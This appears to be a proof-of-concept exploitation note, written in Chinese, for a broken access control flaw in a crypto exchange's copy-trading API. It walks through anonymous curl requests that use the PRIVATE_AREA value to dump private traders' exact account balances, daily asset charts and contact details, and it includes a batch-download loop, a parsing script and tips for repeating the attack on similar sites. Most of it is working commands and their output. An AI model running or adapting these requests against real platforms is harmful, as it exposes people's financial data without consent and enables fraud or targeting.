# 交易所 copy-trading public 接口：私密带单员名录与账户资产匿名暴露

## 前置
无需账号 / Cookie / Authorization；任意 UA，另带 platform: pcweb。
必须 curl --noproxy '*' 直连（经 mitm 代理常见 data 为空或被改写，会误判为"不存在"）。
串行间隔 ≥2s。

## 1) 基线：默认公开区（先拿总数，判断可分页枚举）
curl -sk --noproxy '*' -H 'platform: pcweb' -A "$ARTEX_UA" \
  'https://<HOST>/mapi/copy-trading-service/public/v1/dealer/show-dealer-list?dealer_identity=PUBLIC_AREA&page_size=100&page_num=1'
# -> HTTP 200 {"code":0,"data":{"total":286,"size":100,"current":1,"pages":3,"records":[...]}}
#    每条已含 user_total_asset 与 user_asset_chart

## 2) 决定性一发：换枚举值 PRIVATE_AREA（前端默认从不发这个值）
curl -sk --noproxy '*' -H 'platform: pcweb' -A "$ARTEX_UA" \
  'https://<HOST>/mapi/copy-trading-service/public/v1/dealer/show-dealer-list?dealer_identity=PRIVATE_AREA&page_size=100&page_num=1' \
  -o private_all.json
# -> HTTP 200 {"code":0,"data":{"total":42,"pages":1,"records":[
#      {"id":831,"dealer_name":"...","dealer_identity":"PRIVATE_AREA",
#       "dealer_assets":493223,"user_total_asset":33005.63812086,
#       "user_asset_chart":[{"dt":"2026-10-30 00:00:00","asset":33005.63812086}, ...]},
#      ... 共 42 条 ]}}

## 3) 单点 detail 同样不校验私密区
curl -sk --noproxy '*' -H 'platform: pcweb' \
  'https://<HOST>/mapi/copy-trading-service/public/v1/dealer/show-dealer-detail?dealer_id=831'
# -> code:0，含 dealer_identity=PRIVATE_AREA / user_total_asset / dealer_assets / join_days /
#    win_percent / pnl_last30day / smart_chart_last30day / user_asset_chart

## 4) 阴性对照（证明暴露面限定为 dealer，不是"所有人资产都能读"）
curl -sk --noproxy '*' 'https://<HOST>/mapi/copy-trading-service/public/v1/dealer/show-dealer-detail?dealer_id=1'
# -> {"code":35400004,"message":"Trader Does Not Exist"}
# show-dealer-positions -> 35400023
# 业务码 35400020 表示"私密模式需邀请码" —— 说明本应是准入控制，实际只是列表默认过滤

## 5) 快速批量落盘
for p in 1 2 3; do
  curl -sk --noproxy '*' -H 'platform: pcweb' \
   "https://<HOST>/mapi/copy-trading-service/public/v1/dealer/show-dealer-list?dealer_identity=PUBLIC_AREA&page_size=100&page_num=$p" \
   -o public_p$p.json; sleep 2
done
python3 -c "
import json
d=json.load(open('private_all.json'))['data']['records']
print(len(d), sum(1 for r in d if r.get('user_total_asset')), sum(1 for r in d if r.get('user_asset_chart')))"
# 样例：42 23 24

## 判据 / 边界
- 成立判据：匿名 200 + code=0 + records[].dealer_identity 回显 PRIVATE_AREA + 出现账户级字段
  （user_total_asset 精确到 8 位小数 / user_asset_chart 逐日曲线）。
- 字段含昵称式姓名与用户自填联系方式（如 introduction 里写微信号），可与真人关联；
  但无 uid/email/mobile —— 别夸大成人身定位。
- 同类站可换的枚举值：PRIVATE_AREA / PRIVATE / PUBLIC_AREA / ALL / 空。
- 常见失败原因：缺 platform 指纹头 → 空 data 或业务错误；走代理被改写；参数名不同（从 bundle grep）。